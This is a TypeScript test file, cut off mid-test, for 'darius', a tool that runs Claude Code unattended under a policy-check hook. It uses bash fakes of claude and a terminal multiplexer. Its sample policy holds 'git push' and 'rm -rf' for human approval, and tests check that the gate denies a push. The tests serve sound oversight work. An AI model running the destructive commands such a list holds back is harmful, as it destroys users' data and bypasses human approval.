/**
 * `darius run-due` and `darius policy-check` (T10): src/runner/*.ts,
 * src/cli/run-due.ts, src/cli/policy-check.ts.
 *
 * The real `claude` is never started. DARIUS_CLAUDE points at a fake: a
 * bash script that records its argv, env and cwd under FAKE_CLAUDE_LOG/<run>/,
 * then acts per FAKE_CLAUDE_MODE (`complete` calls back into `darius run
 * complete`, `hold` into `darius run hold`, `silent` does nothing, `sleep`
 * outlives the timeout), and prints a result JSON line. Since 0.151.0, with
 * `--output-format stream-json` it prints stream events first (a hook line, an
 * init with the session id), some modes give more than one result, and a
 * SIGTERM ends it with exit 143, as the real one (Claude Code 2.1.332).
 * `darius` on the fake's PATH is a symlink to this repo's bin/darius.
 *
 * run-due and policy-check are not wired into src/cli/commands.ts by this
 * task, so their Commands are driven in process; one test spawns a child
 * with real stdin for policy-check.
 */

import { test } from "node:test";
import assert from "node:assert/strict";
import { execFileSync, spawn, spawnSync } from "node:child_process";
import { appendFileSync, existsSync, mkdirSync, mkdtempSync, readdirSync, readFileSync, rmSync, symlinkSync, writeFileSync, chmodSync } from "node:fs";
import { tmpdir } from "node:os";
import { dirname, join } from "node:path";
import { pathToFileURL } from "node:url";

import { parseArgs } from "../src/cli/args.ts";
import { installedDarius, policyCheckCommand, readRunPolicy, stopReason } from "../src/cli/policy-check.ts";
import { profileCommand } from "../src/cli/profile.ts";
import { ritualCommand } from "../src/cli/ritual.ts";
import { runCommand } from "../src/cli/run.ts";
import { claudeHarness } from "../src/harness/claude.ts";
import type { ToolCall } from "../src/harness/contract.ts";
import { decide as gateDecide, forwardsRun, isProtocolCommand, REPORT_MODE_WRITE_VERBS } from "../src/harness/gate.ts";
import type { Command } from "../src/cli/registry.ts";
import { reportScope, runDueCommand, runDueExitCode, verbArgv } from "../src/cli/run-due.ts";
import { appendLine, hostId, readLedger, type LedgerLineInput } from "../src/core/ledger.ts";
import type { JsonValue, LedgerLine, Policy, Ritual } from "../src/core/model.ts";
import { S3NetworkError, type ListedObject, type S3 } from "../src/core/s3.ts";
import { GLOBAL_PROJECT, getBlobText, openProject, sha256Hex } from "../src/core/store.ts";
import { localToday } from "../src/core/sweep.ts";
import { ulid, ulidTime } from "../src/core/ulid.ts";
import { writeLink } from "../src/core/links.ts";
import { markMirrored } from "../src/core/mirror.ts";
import { acknowledgeRun } from "../src/runner/hold.ts";
import { authFailure, failedToday as failedTodayRun, runDue, takeRitualLease, type RunDueOptions } from "../src/runner/run-due.ts";
import { findingCommand } from "../src/cli/finding.ts";
import { candleCommand } from "../src/cli/candle.ts";
import { dueCommand } from "../src/cli/due.ts";
import { blockedDoctorLinesAt } from "../src/cli/ritual-block.ts";
import { collectStatus } from "../src/web/status.ts";
import { collectCandles } from "../src/core/candle-index.ts";
import { blockCandleKey, blockedRituals } from "../src/core/ritual-block.ts";
import { blockAfterFailure, blockCheck } from "../src/runner/ritual-block.ts";
import { followUpReadiness } from "../src/runner/follow-up-ready.ts";
import { NO_KEY_WARNING } from "../src/runner/login.ts";
import { followUpSection, planFollowUp } from "../src/runner/follow-up.ts";
import { runDetail } from "../src/web/status.ts";
import { buildPrompt, preflightGate } from "../src/runner/launch.ts";
import { agentName } from "../src/surface/herdr.ts";
import { FAILING_SKIPS, formatReport, skipAlerts, type BatchReport, type ProjectEntry, type RitualEntry } from "../src/runner/report.ts";
import { harnessCommand } from "../src/cli/harness.ts";
import { readSummary, type RunResult } from "../src/core/result.ts";
import { latestHandoff } from "../src/core/handoff.ts";
import { missingTools, namedTools } from "../src/runner/tools.ts";
import { commitAll, dirty as dirtyFile, initRepo, NO_GIT } from "./helpers/git.ts";
import { readBehindRecord } from "../src/core/checkout-behind.ts";
import { ritualLifecycle } from "../src/core/due.ts";
import { SETUP_UNITS, type Config } from "../src/core/config.ts";
import { writeFakeHc, type FakeHcCall } from "./helpers/fake-hc.ts";

const SANDBOX = mkdtempSync(join(tmpdir(), "darius-runner-"));
process.env.DARIUS_STATE_DIR = join(SANDBOX, "state");
process.env.DARIUS_CONFIG_DIR = join(SANDBOX, "config");
// Since 0.132.0 no `[run] sandbox` key means the box, and the suite has no bwrap (DARIUS_BWRAP
// points at a missing file), so every run here would skip as box-broken. These runs are about
// the runner, not the box: the host says "off", the documented way out.
mkdirSync(process.env.DARIUS_CONFIG_DIR, { recursive: true });
writeFileSync(join(process.env.DARIUS_CONFIG_DIR, "config.toml"), '[run]\nsandbox = "off"\n');
delete process.env.DARIUS_PROJECT;
// Where the Claude adapter looks for a session to resume; never the operator's ~/.claude.
const CLAUDE_HOME = join(SANDBOX, "claude-home");
process.env.CLAUDE_CONFIG_DIR = CLAUDE_HOME;

const REPO = join(import.meta.dirname, "..");
const BIN = join(SANDBOX, "bin");
const FAKE_LOG = join(SANDBOX, "claude-log");
mkdirSync(BIN, { recursive: true });
mkdirSync(FAKE_LOG, { recursive: true });
symlinkSync(join(REPO, "bin", "darius"), join(BIN, "darius"));

/** bash by full path. The Nix build sandbox has no /usr/bin/env for a shebang to use. */
const BASH =
  (process.env.PATH ?? "")
    .split(":")
    .map((dir) => join(dir, "bash"))
    .find((candidate) => candidate.startsWith("/") && existsSync(candidate)) ?? "/bin/bash";

const FAKE_CLAUDE = join(BIN, "fake-claude");
writeFileSync(
  FAKE_CLAUDE,
  `#!${BASH}
set -euo pipefail
if [ "\${1:-}" = --version ]; then printf '%s (Claude Code)\\n' "\${FAKE_CLAUDE_VERSION:-2.1.999}"; exit 0; fi
if [ "\${1:-}" = auth ]; then printf '{"loggedIn":true,"authMethod":"claude.ai","subscriptionType":"max"}\\n'; exit 0; fi
log="$FAKE_CLAUDE_LOG/\${DARIUS_RUN:-no-run}"
mkdir -p "$log"
printf '%s\\0' "$@" > "$log/argv"
printf 'DARIUS_RUN=%s\\nDARIUS_RUN_POLICY=%s\\nDARIUS_PROJECT=%s\\nPWD=%s\\nPATH=%s\\n' \\
  "$DARIUS_RUN" "$DARIUS_RUN_POLICY" "$DARIUS_PROJECT" "$PWD" "$PATH" > "$log/env"
if [ "$DARIUS_PROJECT" = _global ]; then
  markers="$(printf '%s' "\${2:-}" | grep -o 'touch [^ ]*' | cut -d' ' -f2)"
  main="$(printf '%s\\n' "$markers" | sed -n 1p)"
  sub="$(printf '%s\\n' "$markers" | sed -n 2p)"
  gate() {
    printf '{"tool_name":"%s","tool_input":{"command":"%s"},"session_id":"fake-check"%s}' "$1" "$2" "$3" \\
      | darius policy-check --policy "$DARIUS_RUN_POLICY" >/dev/null
  }
  mode="\${FAKE_CLAUDE_CHECK:-obey}"
  # Claude Code makes a folder for the work dir with an empty memory folder in it, even with no session on disk (measured, 2.1.332).
  enc="$(pwd -P | sed 's/[^a-zA-Z0-9]/-/g')"
  mkdir -p "$CLAUDE_CONFIG_DIR/projects/$enc/memory"
  case " $* " in *" --no-session-persistence "*) : ;; *) printf '{}\\n' > "$CLAUDE_CONFIG_DIR/projects/$enc/fake-check.jsonl" ;; esac
  case "$mode" in
    obey|obey-main|ignore-sub) if gate Bash "touch $main" ""; then touch "$main"; fi ;;
    ignore) touch "$main" ;;
  esac
  case "$mode" in
    obey|ignore-sub) gate Agent "" "" || true ;;
  esac
  case "$mode" in
    obey) if gate Bash "touch $sub" ',"agent_id":"fake-sub"'; then touch "$sub"; fi ;;
    ignore-sub) touch "$sub" ;;
  esac
  printf '{"type":"result","is_error":false,"session_id":"fake-check","total_cost_usd":0.0004,"result":"checked"}\\n'
  exit 0
fi
[ -z "\${FAKE_LEASE_FILE:-}" ] || cp "$FAKE_LEASE_FILE" "$log/lease" 2>/dev/null || true
# The real one exits 143 within a second of a SIGTERM (measured on 2.1.332).
trap 'exit 143' TERM
total="\${FAKE_TOTAL:-0.0012}"
sid="\${FAKE_SESSION:-fake-session}"
case " $* " in
  *" stream-json "*) printf '{"type":"system","subtype":"hook_started"}\\n{"type":"system","subtype":"init","session_id":"%s"}\\n' "$sid" ;;
esac
complete_run() {
  result="\${FAKE_CLAUDE_RESULT:-}"
  [ -n "$result" ] || result='{"v":1,"status":"ok","summary":"heartbeat ok"}'
  printf 'heartbeat ok\\n\`\`\`darius-result\\n%s\\n\`\`\`\\n' "$result" \\
    | darius run complete "$DARIUS_RUN" --project "$DARIUS_PROJECT" \\
    --outcome complete --findings-stdin --who claude:fake-session >/dev/null
}
turn_end() { # turns, cost, api ms, subtype
  printf '{"type":"result","subtype":"%s","is_error":false,"num_turns":%s,"duration_ms":1000,"duration_api_ms":%s,"session_id":"%s","total_cost_usd":%s,"result":"done"}\\n' "\${4:-success}" "$1" "$3" "$sid" "$2"
}
case "\${FAKE_CLAUDE_MODE:-complete}" in
  complete) complete_run ;;
  wake)
    turn_end 2 0.004 2520
    printf '{"type":"system","subtype":"task_notification"}\\n{"type":"system","subtype":"init","session_id":"%s"}\\n' "$sid"
    complete_run
    turn_end 1 0.006 3433
    exit 0 ;;
  linger)
    complete_run
    turn_end 2 0.003 1500
    sleep 30 & wait $!
    exit 0 ;;
  inflight)
    turn_end 2 0.002 1200
    complete_run
    sleep 30 & wait $!
    exit 0 ;;
  hold-linger)
    turn_end 2 0.002 1200
    darius run hold "$DARIUS_RUN" --project "$DARIUS_PROJECT" --question "may I push?" --who claude:fake-session >/dev/null
    sleep 30 & wait $!
    exit 0 ;;
  max-turns-second)
    turn_end 2 0.003 1500
    printf '{"type":"result","subtype":"error_max_turns","is_error":true,"num_turns":6,"session_id":"%s","total_cost_usd":0.01,"errors":["Reached maximum number of turns (6)"]}\\n' "$sid"
    exit 1 ;;
  hold)
    darius run hold "$DARIUS_RUN" --project "$DARIUS_PROJECT" --question "may I push?" --who claude:fake-session >/dev/null ;;
  sleep) sleep 31.7 & wait $! ;;
  init-auth)
    printf 'Invalid API key · Please run /login\\n' >&2
    exit 1 ;;
  silent) : ;;
  max-turns)
    printf '{"type":"result","subtype":"error_max_turns","is_error":true,"num_turns":6,"session_id":"fake-session","total_cost_usd":0.01,"errors":["Reached maximum number of turns (6)"]}\\n'
    exit 1 ;;
  exec-error)
    printf '{"type":"result","subtype":"error_during_execution","is_error":true,"session_id":"fake-session","total_cost_usd":0,"errors":["boom"]}\\n'
    exit 1 ;;
  rate-limit)
    printf '{"type":"result","subtype":"success","is_error":true,"terminal_reason":"api_error","api_error_status":429,"session_id":"fake-session","total_cost_usd":0,"result":"slow down"}\\n'
    exit 1 ;;
  spend)
    printf '{"type":"result","subtype":"error_max_budget_usd","is_error":true,"terminal_reason":"budget_exhausted","session_id":"fake-session","total_cost_usd":5.1,"errors":["Reached maximum budget ($5)"]}\\n'
    exit 1 ;;
  not-found) exit 127 ;;
  auth)
    printf '{"type":"result","subtype":"success","is_error":true,"terminal_reason":"api_error","api_error_status":401,"session_id":"fake-session","total_cost_usd":0,"result":"Failed to authenticate. API Error: 401 OAuth access token has expired. Re-authenticate to continue."}\\n'
    exit 1 ;;
esac
printf '{"type":"result","is_error":false,"session_id":"%s","total_cost_usd":%s,"result":"done"}\\n' "$sid" "$total"
`,
);
chmodSync(FAKE_CLAUDE, 0o755);
// A program the follow_up_may test names in `may`. run-due skips a ritual as
// tool-missing when a program in `may` is not on PATH, and the Nix build
// sandbox has no pnpm. The test never runs it; the stub only has to be found.
const FAKE_PNPM = join(BIN, "pnpm");
writeFileSync(FAKE_PNPM, `#!${BASH}\nexit 0\n`);
chmodSync(FAKE_PNPM, 0o755);
process.env.DARIUS_CLAUDE = FAKE_CLAUDE;
// The fake's default version has passed its gate check, so run-due starts it
// at once; the gate check tests below give the fake a new version.
appendLine(openProject("_global", { create: true }), { who: "test", type: "harness.checked", harness: "claude", version: "2.1.999", outcome: "passed" });
// Never the operator's live herdr: tests that need one use FAKE_HERDR below.
process.env.DARIUS_HERDR = join(SANDBOX, "no-herdr");
// Nor its live hc core: tests that need one use the fake below.
process.env.DARIUS_HC = join(SANDBOX, "no-hc");
const FAKE_HC_DIR = join(SANDBOX, "hc");
mkdirSync(FAKE_HC_DIR, { recursive: true });
const FAKE_HC = writeFakeHc(FAKE_HC_DIR);

/**
 * A fake herdr: enough of the CLI for the herdr surface. `agent prompt`
 * starts the fake claude in the background with the env the tab was
 * created with. `agent get` reports $FAKE_HERDR_DIR/status (default
 * working), or agent_not_found when that file says gone. Every call is
 * logged to $FAKE_HERDR_DIR/calls, one line each. Tabs count up from w9:t2;
 * an agent name that started once is taken (agent_name_taken), as in herdr
 * while the old pane is open.
 */
const FAKE_HERDR = join(BIN, "fake-herdr");
const FAKE_HERDR_DIR = join(SANDBOX, "herdr");
mkdirSync(FAKE_HERDR_DIR, { recursive: true });
writeFileSync(
  FAKE_HERDR,
  `#!${BASH}
set -euo pipefail
dir="$FAKE_HERDR_DIR"
printf '%s\n' "$*" >> "$dir/calls"
case "$1 \${2:-}" in
  "status "*) printf 'server:\n  status: running\n' ;;
  "workspace list") printf '{"result":{"type":"workspace_list","workspaces":[]}}\n' ;;
  "workspace create") printf '{"result":{"workspace":{"workspace_id":"w9"},"tab":{"tab_id":"w9:t1"},"root_pane":{"pane_id":"w9:p1"}}}\n' ;;
  "tab create")
    : > "$dir/tab.env"
    while [ $# -gt 0 ]; do
      if [ "$1" = "--env" ]; then printf 'export %q\n' "$2" >> "$dir/tab.env"; shift; fi
      shift
    done
    n=$(( $(cat "$dir/tab-count" 2>/dev/null || echo 1) + 1 )); echo "$n" > "$dir/tab-count"
    printf '{"result":{"tab":{"tab_id":"w9:t%s"},"root_pane":{"pane_id":"w9:p%s"}}}\n' "$n" "$n" ;;
  "agent start")
    if grep -qx "$3" "$dir/agents" 2>/dev/null; then
      printf '{"error":{"code":"agent_name_taken","message":"agent name %s is taken"}}\n' "$3" >&2; exit 1
    fi
    if [ -e "$dir/start-blocked" ]; then
      printf '{"error":{"code":"agent_not_ready","message":"agent is blocked during startup"}}\n' >&2; exit 1
    fi
    if [ ! -e "$dir/shell-ready" ]; then
      : > "$dir/shell-ready"
      printf '{"error":{"code":"agent_pane_busy","message":"agent target pane is not an available shell"}}\n' >&2; exit 1
    fi
    printf '%s\n' "$3" >> "$dir/agents"
    printf '{"result":{"type":"agent_started"}}\n' ;;
  "agent prompt")
    ( set +u; . "$dir/tab.env"; "$FAKE_CLAUDE" -p >/dev/null 2>&1 ) &
    printf '{"result":{"type":"agent_prompted"}}\n' ;;
  "agent get")
    status="$(cat "$dir/status" 2>/dev/null || echo working)"
    if [ "$status" = gone ]; then
      printf '{"error":{"code":"agent_not_found","message":"agent target x not found"}}\n' >&2; exit 1
    fi
    printf '{"result":{"agent":{"agent_status":"%s"}}}\n' "$status" ;;
  "tab close") printf '{"result":{"type":"ok"}}\n' ;;
  "pane run") printf '{"result":{"type":"ok"}}\n' ;;
  "pane wait-output")
    if [ -e "$dir/mask-lost" ]; then
      printf '{"error":{"code":"timeout","message":"no match"}}\n' >&2; exit 1
    fi
    printf '{"result":{"type":"ok"}}\n' ;;
  "pane process-info")
    names="$(cat "$dir/foreground" 2>/dev/null || echo bwrap)"
    printf '{"result":{"process_info":{"foreground_processes":[{"name":"%s","pid":1}]}}}\n' "$names" ;;
  *) printf '{"error":{"code":"unknown","message":"fake herdr: %s"}}\n' "$*" >&2; exit 1 ;;
esac
`,
);
chmodSync(FAKE_HERDR, 0o755);
process.env.FAKE_HERDR_DIR = FAKE_HERDR_DIR;
process.env.FAKE_CLAUDE = FAKE_CLAUDE;
process.env.FAKE_CLAUDE_LOG = FAKE_LOG;
process.env.PATH = `${BIN}:${process.env.PATH ?? ""}`;

const HEARTBEAT_POLICY: Policy = {
  mode: "report",
  may: ["Bash(darius *)", "Bash(date)"],
  hold: ["git push", "rm -rf"],
  model: "haiku",
  max_turns: 6,
};

function seedRitual(project: string, opts: { slug?: string; policy?: Policy; importedFrom?: string; followUp?: "headless" } = {}): string {
  const slug = opts.slug ?? "heartbeat";
  const now = new Date().toISOString();
  const header: Ritual = {
    id: ulid(),
    kind: "ritual",
    slug,
    title: "Heartbeat",
    created: now,
    updated: now,
    tags: [],
    cadence: "1d",
    anchor: "due",
    policy: opts.policy ?? HEARTBEAT_POLICY,
  };
  if (opts.importedFrom !== undefined) header.imported_from = opts.importedFrom;
  if (opts.followUp !== undefined) header.follow_up = opts.followUp;
  openProject(project, { create: true }).writeItem(
    { header, body: "Run `darius --version` and `date`, then complete the run.\n" },
    { who: "test" },
  );
  return slug;
}

interface CliRun {
  code: number;
  stdout: string;
  stderr: string;
}

async function runCli(command: Command, argv: string[], stdin?: string): Promise<CliRun> {
  const args = parseArgs(argv);
  if (stdin !== undefined) args.stdin = stdin;
  const out: string[] = [];
  const err: string[] = [];
  const { log, error } = console;
  console.log = (...parts: string[]) => out.push(parts.join(" "));
  console.error = (...parts: string[]) => err.push(parts.join(" "));
  try {
    const code = await command.run(args);
    return { code, stdout: out.join("\n"), stderr: err.join("\n") };
  } finally {
    console.log = log;
    console.error = error;
  }
}

async function runDueJson(project: string, extra: string[] = []): Promise<{ code: number; report: RunDueJson }> {
  const result = await runCli(runDueCommand, ["--unattended", "--json", "--project", project, ...extra]);
  return { code: result.code, report: JSON.parse(result.stdout) };
}

interface RunDueJson {
  ok: boolean;
  harnessChecks?: { harness: string; version: string; outcome: string; costUsd?: number; detail?: string; run?: string }[];
  projects: { project: string; rituals: { slug: string; action: string; reason?: string; detail?: string; run?: string; end?: string; questions?: string[]; sessionId?: string; timedOut?: boolean; durationMs?: number; warnings?: string[] }[] }[];
}

function ritualsOf(report: RunDueJson): RunDueJson["projects"][number]["rituals"] {
  return report.projects[0]?.rituals ?? [];
}

function linesOf(project: string, type: string): LedgerLine[] {
  return readLedger(openProject(project)).filter((line) => line.type === type);
}

function fakeArgv(run: string): string[] {
  return readFileSync(join(FAKE_LOG, run, "argv"), "utf8").split("\0").slice(0, -1);
}

function fakeEnv(run: string): Map<string, string> {
  const lines = readFileSync(join(FAKE_LOG, run, "env"), "utf8").trim().split("\n");
  return new Map(lines.map((line) => [line.slice(0, line.indexOf("=")), line.slice(line.indexOf("=") + 1)]));
}

/** The values after `flag` up to the next `--` flag. */
function flagValues(argv: string[], flag: string): string[] {
  const start = argv.indexOf(flag);
  if (start === -1) return [];
  const rest = argv.slice(start + 1);
  const end = rest.findIndex((token) => token.startsWith("--"));
  return end === -1 ? rest : rest.slice(0, end);
}

// --- run-due ------------------------------------------------------------------------

test("run-due starts one run with the policy's model, turns and tools; the run completes; a second run-due starts nothing", async () => {
  const project = "rd-happy";
  seedRitual(project);
  process.env.FAKE_CLAUDE_MODE = "complete";

  const first = await runDueJson(project);
  assert.equal(first.code, 0, JSON.stringify(first.report));
  const entries = ritualsOf(first.report);
  assert.equal(entries.length, 1);
  const entry = entries[0];
  assert.equal(entry?.action, "started");
  assert.equal(entry?.end, "complete");
  assert.equal(entry?.sessionId, "fake-session");
  const run = entry?.run ?? "";

  assert.equal(linesOf(project, "run.started").length, 1);
  const completed = linesOf(project, "run.completed");
  assert.equal(completed.length, 1);
  assert.equal(completed[0]?.run, run);
  assert.equal(completed[0]?.outcome, "complete");
  assert.equal(linesOf(project, "run.started")[0]?.who, "timer");

  const argv = fakeArgv(run);
  assert.equal(argv[0], "-p");
  assert.deepEqual(flagValues(argv, "--model"), ["haiku"]);
  assert.deepEqual(flagValues(argv, "--max-turns"), ["6"]);
  // 0.151.0: the stream, one event per line; with -p it needs --verbose.
  assert.deepEqual(flagValues(argv, "--output-format"), ["stream-json"]);
  assert.ok(argv.includes("--verbose"));
  // No profile: permissions skipped (0.20.0), so the darius gate alone decides.
  assert.ok(argv.includes("--dangerously-skip-permissions"));
  assert.equal(argv.includes("--permission-prompts"), false);
  assert.equal(argv.includes("--allowedTools"), false);
  assert.deepEqual(flagValues(argv, "--disallowedTools"), ["NotebookEdit", "WebFetch", "WebSearch", "Agent"]);

  const env = fakeEnv(run);
  const root = openProject(project).root;
  const runDir = join(root, "runs", run);
  assert.equal(env.get("DARIUS_RUN"), run);
  assert.equal(env.get("DARIUS_PROJECT"), project);
  assert.equal(env.get("DARIUS_RUN_POLICY"), join(runDir, "policy.json"));
  assert.equal(env.get("PWD"), root);
  assert.ok(env.get("PATH")?.split(":").some((part) => part.endsWith("/.local/bin")));

  const settings = JSON.parse(readFileSync(join(runDir, "settings.json"), "utf8"));
  const hook = settings.hooks.PreToolUse[0];
  assert.equal(hook.matcher, "*", "permissions skipped: the hook sees every tool");
  assert.equal(hook.hooks[0].command, join(REPO, "bin", "darius"));
  assert.deepEqual(hook.hooks[0].args, ["policy-check", "--policy", join(runDir, "policy.json")]);
  const stop = settings.hooks.Stop[0];
  assert.equal(stop.matcher, undefined, "the stop hook has no matcher");
  assert.deepEqual(stop.hooks[0].args, ["policy-check", "--policy", join(runDir, "policy.json"), "--stop"], "the stop hook is the gate with --stop (0.136.0)");
  assert.deepEqual(flagValues(argv, "--settings"), [join(runDir, "settings.json")]);
  const prompt = readFileSync(join(runDir, "prompt.md"), "utf8");
  assert.match(prompt, new RegExp(`darius run complete ${run} --project ${project} --outcome complete --findings-stdin`));
  assert.match(prompt, new RegExp(`darius run hold ${run} --project ${project} --question`));
  assert.match(prompt, /hand in your findings by running this command with the Bash tool\. Do not write the findings or the result block as a chat message/u, "step 3 asks for the command, not a chat reply (0.136.0)");
  assert.ok(prompt.indexOf("## Style") > 0 && prompt.indexOf("## Style") < prompt.indexOf("## Result"), "the style section comes before Result");
  assert.match(prompt, /At most 4000 characters\./u);
  assert.match(prompt, /## Shell commands\n\nThe policy hook checks every shell call\./u, "a full-gate run gets the shell forms section (0.66.0)");

  const second = await runDueJson(project);
  assert.equal(second.code, 0);
  assert.deepEqual(ritualsOf(second.report), []);
  assert.equal(linesOf(project, "run.started").length, 1);
});

test("a claude that exits without completing leaves run.completed failed with the result blob; run-due does not relaunch it today", async () => {
  const project = "rd-silent";
  seedRitual(project);
  process.env.FAKE_CLAUDE_MODE = "silent";

  const first = await runDueJson(project);
  assert.equal(first.code, 1);
  const entry = ritualsOf(first.report)[0];
  assert.equal(entry?.end, "failed");
  const completed = linesOf(project, "run.completed");
  assert.equal(completed.length, 1);
  assert.equal(completed[0]?.outcome, "failed");
  assert.equal(completed[0]?.who, "timer");
  assert.equal(completed[0]?.session_id, "fake-session");
  const sha = String(completed[0]?.findings_sha);
  assert.match(sha, /^[0-9a-f]{64}$/);
  const blob = JSON.parse(getBlobText(openProject(project), sha) ?? "{}");
  assert.equal(blob.reason, "claude exited without completing or holding the run");
  assert.equal(blob.result.session_id, "fake-session");

  process.env.FAKE_CLAUDE_MODE = "complete";
  const again = await runDueJson(project);
  assert.equal(again.code, 0);
  const skipped = ritualsOf(again.report)[0];
  assert.equal(skipped?.action, "skipped");
  assert.equal(skipped?.reason, "failed-today");
  assert.equal(linesOf(project, "run.started").length, 1);
});

test("a run that the model holds stays held and is reported with its question", async () => {
  const project = "rd-hold";
  seedRitual(project);
  process.env.FAKE_CLAUDE_MODE = "hold";
  const result = await runDueJson(project);
  assert.equal(result.code, 0);
  const entry = ritualsOf(result.report)[0];
  assert.equal(entry?.end, "held");
  assert.deepEqual(entry?.questions, ["may I push?"]);
  assert.equal(linesOf(project, "run.completed").length, 0);

  const next = await runDueJson(project);
  assert.equal(ritualsOf(next.report)[0]?.reason, "held");
  assert.equal(linesOf(project, "run.started").length, 1);
});

test("the run timeout kills the claude process group and fails the run", async () => {
  const project = "rd-timeout";
  seedRitual(project);
  process.env.FAKE_CLAUDE_MODE = "sleep";
  const started = Date.now();
  const result = await runDueJson(project, ["--timeout", "1"]);
  assert.ok(Date.now() - started < 10_000);
  const entry = ritualsOf(result.report)[0];
  assert.equal(entry?.end, "failed");
  assert.equal(entry?.timedOut, true);
  const pgrep = (() => {
    try {
      return execFileSync("pgrep", ["-f", "sleep 31.7"], { encoding: "utf8" });
    } catch {
      return "";
    }
  })();
  assert.equal(pgrep.trim(), "", "the fake's sleep must not outlive the timeout");
});

test("policy mode off is never started; --dry-run starts and writes nothing", async () => {
  const project = "rd-off";
  seedRitual(project, { slug: "manual-one", policy: { mode: "off", may: [], hold: [] } });
  seedRitual(project, { slug: "heartbeat" });
  const before = readLedger(openProject(project)).length;

  const dry = await runCli(runDueCommand, ["--dry-run", "--json", "--project", project]);
  assert.equal(dry.code, 0);
  const rituals = ritualsOf(JSON.parse(dry.stdout));
  assert.deepEqual(
    rituals.map((ritual) => [ritual.slug, ritual.action, ritual.reason ?? ""]),
    [
      ["heartbeat", "would-start", ""],
      ["manual-one", "skipped", "policy-off"],
    ],
  );
  assert.equal(readLedger(openProject(project)).length, before);
});

test("run-due without --unattended or --dry-run is a usage error", async () => {
  await assert.rejects(runCli(runDueCommand, ["--project", "rd-off"]), /--unattended/);
});

test("a fresh local ritual lease blocks the run and exits 0 (quiet skip); an expired one is taken over", async () => {
  const project = "rd-lease";
  seedRitual(project);
  process.env.FAKE_CLAUDE_MODE = "complete";
  const leaseDir = join(openProject(project).root, "leases");
  mkdirSync(leaseDir, { recursive: true });
  const leaseFile = join(leaseDir, "ritual-heartbeat.lock");
  const fresh = { holder: "otherhost:1", host: "otherhost", pid: 1, run: "X", expires: new Date(Date.now() + 60_000).toISOString() };
  writeFileSync(leaseFile, JSON.stringify(fresh));

  const blocked = await runDueJson(project);
  assert.equal(blocked.code, 0);
  assert.equal(ritualsOf(blocked.report)[0]?.reason, "lease-held");
  assert.equal(linesOf(project, "run.started").length, 0);

  writeFileSync(leaseFile, JSON.stringify({ ...fresh, expires: new Date(Date.now() - 1000).toISOString() }));
  const taken = await runDueJson(project);
  assert.equal(taken.code, 0);
  assert.equal(ritualsOf(taken.report)[0]?.end, "complete");
  assert.equal(existsSync(leaseFile), false, "the lease is released after the run");
});

// --- remote lease ---------------------------------------------------------------------

function throwOffline(): never {
  throw new S3NetworkError("connection refused", {});
}

interface MemoryS3 extends S3 {
  objects: Map<string, string>;
}

function memoryS3(opts: { isOffline?: boolean } = {}): MemoryS3 {
  const objects = new Map<string, string>();
  const decoder = new TextDecoder();
  return {
    objects,
    async put(key, body, o) {
      if (opts.isOffline === true) throwOffline();
      if (o?.ifNoneMatch === true && objects.has(key)) return { conflict: true };
      objects.set(key, body instanceof Uint8Array ? decoder.decode(body) : body);
      return { etag: "e" };
    },
    async get(key) {
      const text = objects.get(key);
      return text === undefined ? null : { body: new TextEncoder().encode(text), etag: "e" };
    },
    async head(key) {
      return objects.has(key) ? { etag: "e", size: 1 } : null;
    },
    async del(key) {
      objects.delete(key);
    },
    async list(): Promise<ListedObject[]> {
      return [];
    },
    async ensureBucket() {
      return "exists";
    },
  };
}

test("the S3 ritual lease is exclusive, released by its holder, taken over once expired, and offline is reported", async () => {
  const project = openProject("rd-remote", { create: true });
  const s3 = memoryS3();
  const request = { project, slug: "heartbeat", run: "R1", s3, ttlMs: 60_000 };
  const key = "rd-remote/leases/ritual-heartbeat.json";

  const first = await takeRitualLease(request, "hostA");
  assert.ok("handle" in first);
  assert.ok(s3.objects.has(key));
  const second = await takeRitualLease({ ...request, run: "R2" }, "hostB");
  assert.ok("blocked" in second && second.blocked === "lease-held");
  if ("handle" in first) await first.handle.release();
  assert.equal(s3.objects.has(key), false);

  s3.objects.set(key, JSON.stringify({ holder: "hostB:9", host: "hostB", pid: 9, run: "R0", expires: "2000-01-01T00:00:00.000Z" }));
  const takeover = await takeRitualLease(request, "hostA");
  assert.ok("handle" in takeover);
  assert.match(s3.objects.get(key) ?? "", /hostA/);

  const offline = await takeRitualLease({ ...request, s3: memoryS3({ isOffline: true }) }, "hostA");
  assert.ok("blocked" in offline && offline.blocked === "lease-offline");
});

// --- policy-check ------------------------------------------------------------------------

interface RunningRun {
  policyFile: string;
  run: string;
}

/** A ritual with a running run (the run.started line run-due writes) and its policy.json. */
function seedRunningRun(project: string, mode: Policy["mode"]): RunningRun {
  seedRitual(project, { policy: { ...HEARTBEAT_POLICY, mode } });
  const run = ulid();
  appendLine(openProject(project), { who: "timer", type: "run.started", item: "ritual/heartbeat", run });
  const policyFile = join(SANDBOX, `${project}-policy.json`);
  writeFileSync(
    policyFile,
    JSON.stringify({ v: 1, project, ritual: "heartbeat", run, mode, may: HEARTBEAT_POLICY.may, hold: HEARTBEAT_POLICY.hold }),
  );
  return { policyFile, run };
}

function bashHook(command: string, cwd?: string): string {
  const payload = { session_id: "sess-1", hook_event_name: "PreToolUse", tool_name: "Bash", tool_input: { command } };
  return JSON.stringify(cwd === undefined ? payload : { ...payload, cwd });
}

/**
 * A running follow-up run as darius starts one: its policy.json carries the
 * grants and the run's dir, and run.started records the file's sha256.
 */
function seedGrantedRun(project: string, mode: Policy["mode"], extra: { grants: string[] }): RunningRun & { cwd: string } {
  seedRitual(project, { policy: { ...HEARTBEAT_POLICY, mode } });
  const run = ulid();
  const cwd = join(SANDBOX, `${project}-checkout`);
  mkdirSync(cwd, { recursive: true });
  const policyFile = join(SANDBOX, `${project}-policy.json`);
  const text = JSON.stringify({ v: 1, project, ritual: "heartbeat", run, mode, may: HEARTBEAT_POLICY.may, hold: HEARTBEAT_POLICY.hold, follow_up_of: "01PARENT", cwd, ...extra });
  writeFileSync(policyFile, text);
  appendLine(openProject(project), { who: "timer", type: "run.started", item: "ritual/heartbeat", run, follow_up_of: "01PARENT", policy_sha: sha256Hex(text) });
  return { policyFile, run, cwd };
}

test("policy-check denies a hold-listed git push, appends run.held once, then denies everything", async () => {
  const project = "pc-hold";
  const { policyFile, run } = seedRunningRun(project, "act");

  const push = await runCli(policyCheckCommand, ["--policy", policyFile], bashHook("git push origin main"));
  assert.equal(push.code, 2);
  const decision = JSON.parse(push.stdout);
  assert.equal(decision.hookSpecificOutput.hookEventName, "PreToolUse");
  assert.equal(decision.hookSpecificOutput.permissionDecision, "deny");
  assert.match(decision.hookSpecificOutput.permissionDecisionReason, /git push/);
  const held = linesOf(project, "run.held");
